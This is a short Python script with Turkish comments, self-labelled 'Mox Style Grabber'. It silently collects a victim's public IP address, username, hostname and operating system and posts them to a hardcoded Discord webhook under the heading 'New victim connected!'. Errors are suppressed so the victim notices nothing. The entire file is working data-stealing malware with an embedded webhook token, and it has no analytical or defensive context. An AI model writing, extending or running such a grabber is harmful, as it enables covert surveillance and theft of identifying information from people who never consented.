import requests
import socket
import getpass
import platform
import os

# Webhook URL'ni buraya yapıştır
WEBHOOK_URL = "https://discordapp.com/api/webhooks/1455717864647688255/y-nRz0QxD_N3v0GUtV49PBlr9Y4w1axOtAfkUaRAz7Wjof2QmBgo9GMMv8QXjnddSVEy"

def get_public_ip():
    try:
        return requests.get('https://api.ipify.org').text
    except:
        return "Bilinmiyor"

def send_to_webhook():
    ip = get_public_ip()
    username = getpass.getuser()
    hostname = socket.gethostname()
    system = platform.system() + " " + platform.release()

    embed = {
        "title": "Yeni Kurban Bağlandı!",
        "description": f"**Kullanıcı:** {username}\n**Bilgisayar:** {hostname}\n**IP:** {ip}\n**Sistem:** {system}",
        "color": 16711680,  # Kırmızı
        "footer": {
            "text": "By Mox Style Grabber"
        }
    }

    data = {
        "username": "Logger",
        "avatar_url": "https://i.imgur.com/XXXXXXX.png",  # İsteğe bağlı avatar
        "embeds": [embed]
    }

    try:
        requests.post(WEBHOOK_URL, json=data)
    except:
        pass  # Hata olsa bile script çökmesin

if __name__ == "__main__":
    send_to_webhook()